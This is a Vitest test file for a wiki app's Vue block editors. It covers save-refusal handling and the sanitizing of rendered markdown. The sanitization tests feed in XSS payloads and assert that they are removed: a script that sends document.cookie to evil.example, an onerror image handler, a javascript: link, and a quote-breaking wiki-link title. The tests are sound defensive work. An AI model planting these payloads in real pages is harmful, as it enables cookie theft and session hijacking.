/**
 * What an inline block editor does with a save the server refused (KOL-156).
 *
 * All four block editors are here rather than in a file each: they are the same
 * component four times over — a pencil, a draft seeded from `block.data`, a
 * Save — and the thing under test is the one line they share. The text block is
 * driven in full (it is where the bug was found, TextBlock.vue:78) and the other
 * three are driven through the table at the bottom.
 *
 * The bug: `await emit('save', …)` awaited `undefined`, because Vue's `emit`
 * returns no handler result. So `isEditing.value = false` ran in the same tick
 * the request was sent, and a refusal — 403 for a viewer, a 400 from the block
 * validator, a 409 — arrived as a toast over a block that had already closed
 * its editor and reverted to the stored content. The page's save is now a
 * function prop (`onSave`) that reports whether the entity was written, and
 * nothing less than `true` closes an editor.
 *
 * `onSave` is passed as a prop here; `@save="…"` on the component is what fills
 * it in from the page. That the whole chain — block editor → BlockList →
 * EntityDetail → WikiLayout — carries the answer back is pinned end to end in
 * WikiLayout.test.js, over a refused `editEntity`.
 *
 * Falsification: close the editor unconditionally again (`isEditing.value =
 * false` after the await) and every "refused" case below fails on the draft it
 * no longer has; report success for a refusal (`!== false` instead of `===
 * true`) and the "reported nothing" case fails.
 *
 * Each editor also reports its open/closed state to the list as
 * `edit-start`/`edit-end`, which is what holds the one-at-a-time rule
 * (KOL-166). `edit-end` is paired with the editor *actually closing*, so a
 * refused save emits nothing — the list would otherwise hand every other block
 * its pencil back while this one still holds a draft of the same entity. The
 * rule itself, including the four gates it switches, is in BlockList.test.js.
 */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { ref } from 'vue';
import { mount, flushPromises } from '@vue/test-utils';
import TextBlock from './TextBlock.vue';
import AttributeBlock from './AttributeBlock.vue';
import QuoteBlock from './QuoteBlock.vue';
import TimelineEventBlock from './TimelineEventBlock.vue';

const textBlock = () => ({ _id: 'b1', type: 'text', order: 0, data: { markdown: 'The stored paragraph.' } });

beforeEach(() => {
  localStorage.setItem('INLINE_EDIT_LOG_LEVEL', 'off');
});

/** A promise this test settles by hand, so a save can sit in flight. */
function deferred() {
  let settle;
  const promise = new Promise((resolve) => { settle = resolve; });
  return { promise, settle };
}

/** Mounts the block, opens its editor with the pencil and types `markdown`. */
async function typeInto(onSave, markdown, block = textBlock()) {
  const wrapper = mount(TextBlock, { props: { block, canEdit: true, onSave } });
  await wrapper.get('.block-toolbar .icon-btn').trigger('click');
  await wrapper.get('textarea').setValue(markdown);
  return wrapper;
}

const saveButton = (wrapper) => wrapper.get('.block-edit-actions .primary');
const editing = (wrapper) => wrapper.find('.block-edit').exists();

describe('TextBlock inline editor', () => {
  it('keeps the editor open and the typed markdown when the write is refused', async () => {
    const onSave = vi.fn(async () => false);
    const wrapper = await typeInto(onSave, 'Half a thought, not yet retypeable.');

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    expect(onSave).toHaveBeenCalledWith({ markdown: 'Half a thought, not yet retypeable.' });
    // Open, with what was typed — not the stored paragraph, and not nothing.
    expect(editing(wrapper)).toBe(true);
    expect(wrapper.get('textarea').element.value).toBe('Half a thought, not yet retypeable.');
    expect(wrapper.find('.markdown-body').exists()).toBe(false);
    // And the editor is usable again: Save is not left spinning on a request
    // that has already come back.
    expect(saveButton(wrapper).attributes('disabled')).toBeUndefined();
    expect(saveButton(wrapper).text()).toBe('Save');
  });

  it('closes the editor when the write lands', async () => {
    const onSave = vi.fn(async () => true);
    const wrapper = await typeInto(onSave, 'A finished paragraph.');

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    expect(editing(wrapper)).toBe(false);
    // The rendered view is the block's own data, which is the page's to replace
    // once the write it just made comes back.
    expect(wrapper.get('.markdown-body').text()).toContain('The stored paragraph.');
  });

  it('holds the editor open while the write is in flight, rather than closing on the request', async () => {
    const { promise, settle } = deferred();
    const wrapper = await typeInto(() => promise, 'In flight.');

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    // The old code had closed by now: the await was over before the request was.
    expect(editing(wrapper)).toBe(true);
    expect(saveButton(wrapper).attributes('disabled')).toBeDefined();
    expect(wrapper.find('.block-edit-actions .spinner').exists()).toBe(true);

    settle(true);
    await flushPromises();
    expect(editing(wrapper)).toBe(false);
  });

  it('keeps the draft when the page reported nothing at all, or threw', async () => {
    for (const onSave of [async () => undefined, async () => { throw Object.assign(new Error('NOT_WORKSPACE_EDITOR'), { status: 403 }); }]) {
      const wrapper = await typeInto(onSave, 'Still mine.');

      await saveButton(wrapper).trigger('click');
      await flushPromises();

      expect(editing(wrapper)).toBe(true);
      expect(wrapper.get('textarea').element.value).toBe('Still mine.');
      wrapper.unmount();
    }
  });

  it('keeps the draft when nothing is listening for the save', async () => {
    const wrapper = await typeInto(undefined, 'Nobody is listening.');

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    expect(editing(wrapper)).toBe(true);
    expect(wrapper.get('textarea').element.value).toBe('Nobody is listening.');
  });

  /**
   * The events `BlockList` holds the one-at-a-time rule on (KOL-166). The
   * listeners were bound on this component from KOL-156 and it emitted
   * neither, so the rule never engaged at all; what matters here is that
   * `edit-end` is paired with the editor *actually closing*, since the list
   * hands every other block its pencil back on it.
   */
  it('reports opening its editor, so the list can lock the other blocks', async () => {
    const wrapper = await typeInto(async () => true, 'Typed.');

    expect(wrapper.emitted('edit-start')).toHaveLength(1);
    expect(wrapper.emitted('edit-end')).toBeUndefined();
  });

  it('reports closing on Cancel, naming Cancel as the reason', async () => {
    const wrapper = await typeInto(async () => true, 'Abandoned.');

    await wrapper.get('.block-edit-actions .btn-sm:not(.primary)').trigger('click');

    expect(editing(wrapper)).toBe(false);
    expect(wrapper.emitted('edit-end')).toEqual([['cancel']]);
  });

  it('reports closing on a save that landed, naming the save as the reason', async () => {
    const wrapper = await typeInto(async () => true, 'Finished.');

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    expect(editing(wrapper)).toBe(false);
    expect(wrapper.emitted('edit-end')).toEqual([['saved']]);
  });

  it('reports nothing when the save was refused, because the editor did not close', async () => {
    const wrapper = await typeInto(async () => false, 'Still mine.');

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    expect(editing(wrapper)).toBe(true);
    // Reporting a close here would hand the other blocks their pencils back
    // while this one still holds a draft of the same entity.
    expect(wrapper.emitted('edit-start')).toHaveLength(1);
    expect(wrapper.emitted('edit-end')).toBeUndefined();
  });

  it('says at the light tier which editor stayed open and that the text is still there', async () => {
    localStorage.setItem('INLINE_EDIT_LOG_LEVEL', 'light');
    const said = vi.spyOn(console, 'log').mockImplementation(() => {});
    const wrapper = await typeInto(async () => false, 'Refused.');

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    const lines = said.mock.calls.map(([line]) => line).filter((l) => l.startsWith('[inlineEdit:'));
    expect(lines).toHaveLength(1);
    expect(lines[0]).toContain('text block b1');
    expect(lines[0]).toContain('not saved');
    expect(lines[0]).toContain('still holding what was typed');
    // A log line at this tier names where the change came from, not just what
    // changed: which side reported the refusal is the whole question here.
    expect(lines[0]).toContain('source:');
    said.mockRestore();
  });
});

/**
 * What reaches `v-html` (KOL-176).
 *
 * The block's markdown is parsed and then **sanitized** (lib/markdown.js); it
 * used to go from `marked.parse` straight to the DOM, and `marked` has had no
 * `sanitize` option since v5. A text block is written by other members of the
 * workspace (invites, KOL-124), by the generator from a pasted document, and
 * by `POST /import` — and auth is a session cookie, so a block written by an
 * editor executed in the owner's session when the owner read the entity.
 *
 * Here that is tested through the component, over the stored block the user
 * actually sees: the allowlist itself is pinned tag by tag in
 * lib/markdown.test.js. `processWikiLinks` is the component's own half of the
 * hole — it interpolated the raw `[[…]]` title into `class` and
 * `data-wiki-title`, and the `[^\]]+` it captures admits a double quote.
 *
 * Falsification: drop the sanitize pass and the first three cases fail; drop
 * the `escapeHtml` calls in `processWikiLinks` and the quoted-title case fails;
 * over-tighten the allowlist and the "still renders" and `followLink` cases
 * fail.
 */
describe('TextBlock rendered markdown', () => {
  const THE_CONDUCTOR = { _id: 'e-conductor', title: 'The Conductor' };

  const render = (markdown, { entities = [THE_CONDUCTOR], followLink = () => {} } = {}) =>
    mount(TextBlock, {
      props: { block: { _id: 'b1', type: 'text', order: 0, data: { markdown } }, canEdit: true },
      global: { provide: { entities: ref(entities), followLink } },
    });

  it('renders the prose and drops the script somebody hid in it', () => {
    const wrapper = render('The train left at dawn.\n\n<script>fetch("https://evil.example/" + document.cookie)</script>\n\nIt has not returned.');
    const html = wrapper.get('.markdown-body').html();

    expect(html).not.toContain('<script');
    expect(html).not.toContain('evil.example');
    expect(wrapper.get('.markdown-body').text()).toContain('The train left at dawn.');
    expect(wrapper.get('.markdown-body').text()).toContain('It has not returned.');
  });

  it('renders the image and drops the handler riding on it', () => {
    const wrapper = render('<img src="/broken.png" onerror="fetch(\'https://evil.example/\')" alt="the engine">');
    const html = wrapper.get('.markdown-body').html();

    expect(html).not.toContain('onerror');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('<img');
    expect(html).toContain('alt="the engine"');
  });

  it('renders a javascript: link as inert text', () => {
    const wrapper = render('[Read the manifest](javascript:alert(document.cookie))');
    const html = wrapper.get('.markdown-body').html();

    expect(html).not.toContain('javascript:');
    expect(wrapper.get('.markdown-body').text()).toContain('Read the manifest');
  });

  it('still renders everything the wiki writes in a note', () => {
    const wrapper = render([
      '## The gauge war',
      '',
      '- broad',
      '- standard',
      '',
      '| gauge | width |',
      '|:------|------:|',
      '| broad | 1676  |',
      '',
      '```js',
      'const gauge = 1676;',
      '```',
      '',
      '![a diagram](https://example.com/gauge.png)',
      '',
      '> All aboard.',
    ].join('\n'));
    const html = wrapper.get('.markdown-body').html();

    expect(html).toContain('<h2>The gauge war</h2>');
    expect(html).toContain('<li>broad</li>');
    expect(html).toContain('<table>');
    expect(html).toContain('align="right"');
    expect(html).toContain('class="language-js"');
    expect(html).toContain('<img src="https://example.com/gauge.png"');
    expect(html).toContain('<blockquote>');
  });

  it('still opens the entity behind a wiki link', async () => {
    const followLink = vi.fn();
    const wrapper = render('Then [[The Conductor]] spoke.', { followLink });

    const link = wrapper.get('.markdown-body .wiki-link');
    expect(link.attributes('data-wiki-id')).toBe('e-conductor');
    expect(link.attributes('data-wiki-title')).toBe('The Conductor');

    await link.trigger('click');
    expect(followLink).toHaveBeenCalledWith('e-conductor', 'The Conductor');
  });

  it('still marks a wiki link to an entity that does not exist', () => {
    const wrapper = render('Then [[The Stoker]] spoke.', { entities: [THE_CONDUCTOR] });

    const link = wrapper.get('.markdown-body .wiki-link');
    expect(link.classes()).toContain('wiki-link--dangling');
    expect(link.attributes('data-wiki-id')).toBe('');
  });

  it('renders a wiki link title holding a quote and an angle bracket as text, not markup', async () => {
    const title = 'a" onmouseover="alert(1)';
    const wrapper = render(`Then [[${title}]] and [[<b>bold</b>]].`);
    const body = wrapper.get('.markdown-body');

    // The quote no longer closes the attribute, so nothing in the rendered
    // block carries an event handler — the attribute it tried to open is just
    // part of a quoted value now.
    const handlers = [...body.element.querySelectorAll('*')]
      .flatMap(el => [...el.attributes].map(a => a.name))
      .filter(name => name.startsWith('on'));
    expect(handlers).toEqual([]);
    // And the angle brackets are text, not an element.
    expect(body.element.querySelector('b')).toBeNull();

    // The title is the user's own text, so it is still *shown* — as text.
    expect(body.text()).toContain(title);
    expect(body.text()).toContain('<b>bold</b>');

    // Both spans are still working links: escaping the attribute did not break
    // the one thing it is for.
    const links = wrapper.findAll('.markdown-body .wiki-link');
    expect(links).toHaveLength(2);
    expect(links[0].attributes('data-wiki-title')).toBe(title);
    expect(links[1].attributes('data-wiki-title')).toBe('<b>bold</b>');
  });

  it('says at the light tier which block rendered short and what went', () => {
    localStorage.setItem('INLINE_EDIT_LOG_LEVEL', 'light');
    const said = vi.spyOn(console, 'log').mockImplementation(() => {});

    render('Kept.\n\n<iframe src="https://evil.example/"></iframe>');

    const lines = said.mock.calls.map(([line]) => line).filter(l => String(l).startsWith('[markdown:'));
    expect(lines).toHaveLength(1);
    expect(lines[0]).toContain('text block b1');
    expect(lines[0]).toContain('<iframe>');
    // Content silently vanishing from a note is the one failure a sanitizer
    // introduces, so the line says where it came from, not just that it went.
    expect(lines[0]).toContain('source:');
    said.mockRestore();
  });
});

/**
 * The other three editors, on the one behaviour they share with the text block.
 * Each entry drives its own primary field, because that is the only thing about
 * them that differs.
 */
const EDITORS = [
  {
    name: 'AttributeBlock',
    component: AttributeBlock,
    block: { _id: 'b2', type: 'attribute', order: 0, data: { label: 'Gauge', value: '1435 mm' } },
    field: '.block-edit input',
    typed: '1000 mm',
    expectSent: { label: 'Gauge', value: '1000 mm' },
    fieldIndex: 1,
  },
  {
    name: 'QuoteBlock',
    component: QuoteBlock,
    block: { _id: 'b3', type: 'quote', order: 0, data: { text: 'All aboard.', attribution: 'The Conductor' } },
    field: '.block-edit textarea',
    typed: 'Mind the gap.',
    expectSent: { text: 'Mind the gap.', attribution: 'The Conductor' },
    fieldIndex: 0,
  },
  {
    name: 'TimelineEventBlock',
    component: TimelineEventBlock,
    block: { _id: 'b4', type: 'timeline_event', order: 0, data: { date: 'Year 42', sortKey: 42, era: 'Steam', description: 'The first run.', linkedEntryId: null } },
    field: '.block-edit textarea',
    typed: 'The first run, rewritten.',
    expectSent: { date: 'Year 42', sortKey: 42, era: 'Steam', description: 'The first run, rewritten.', linkedEntryId: null },
    fieldIndex: 0,
  },
];

describe.each(EDITORS)('$name inline editor', ({ component, block, field, typed, expectSent, fieldIndex }) => {
  const open = async (onSave) => {
    const wrapper = mount(component, { props: { block, canEdit: true, onSave } });
    await wrapper.get('.block-toolbar .icon-btn').trigger('click');
    await wrapper.findAll(field)[fieldIndex].setValue(typed);
    return wrapper;
  };

  it('keeps the editor open and the typed value when the write is refused', async () => {
    const onSave = vi.fn(async () => false);
    const wrapper = await open(onSave);

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    expect(onSave).toHaveBeenCalledWith(expectSent);
    expect(editing(wrapper)).toBe(true);
    expect(wrapper.findAll(field)[fieldIndex].element.value).toBe(typed);
  });

  it('closes the editor when the write lands', async () => {
    const wrapper = await open(vi.fn(async () => true));

    await saveButton(wrapper).trigger('click');
    await flushPromises();

    expect(editing(wrapper)).toBe(false);
  });

  // KOL-166: the same three events, because `BlockList` binds the one-at-a-time
  // rule on all four editors and an editor that stays quiet opts its block out
  // of the rule without anything failing.
  it('reports opening, and closing on Cancel', async () => {
    const wrapper = await open(vi.fn(async () => true));
    expect(wrapper.emitted('edit-start')).toHaveLength(1);
    expect(wrapper.emitted('edit-end')).toBeUndefined();

    await wrapper.get('.block-edit-actions .btn-sm:not(.primary)').trigger('click');

    expect(editing(wrapper)).toBe(false);
    expect(wrapper.emitted('edit-end')).toEqual([['cancel']]);
  });

  it('reports closing on a save that landed, and nothing on one that was refused', async () => {
    const landed = await open(vi.fn(async () => true));
    await saveButton(landed).trigger('click');
    await flushPromises();
    expect(landed.emitted('edit-end')).toEqual([['saved']]);

    const refused = await open(vi.fn(async () => false));
    await saveButton(refused).trigger('click');
    await flushPromises();
    expect(editing(refused)).toBe(true);
    expect(refused.emitted('edit-end')).toBeUndefined();
  });
});
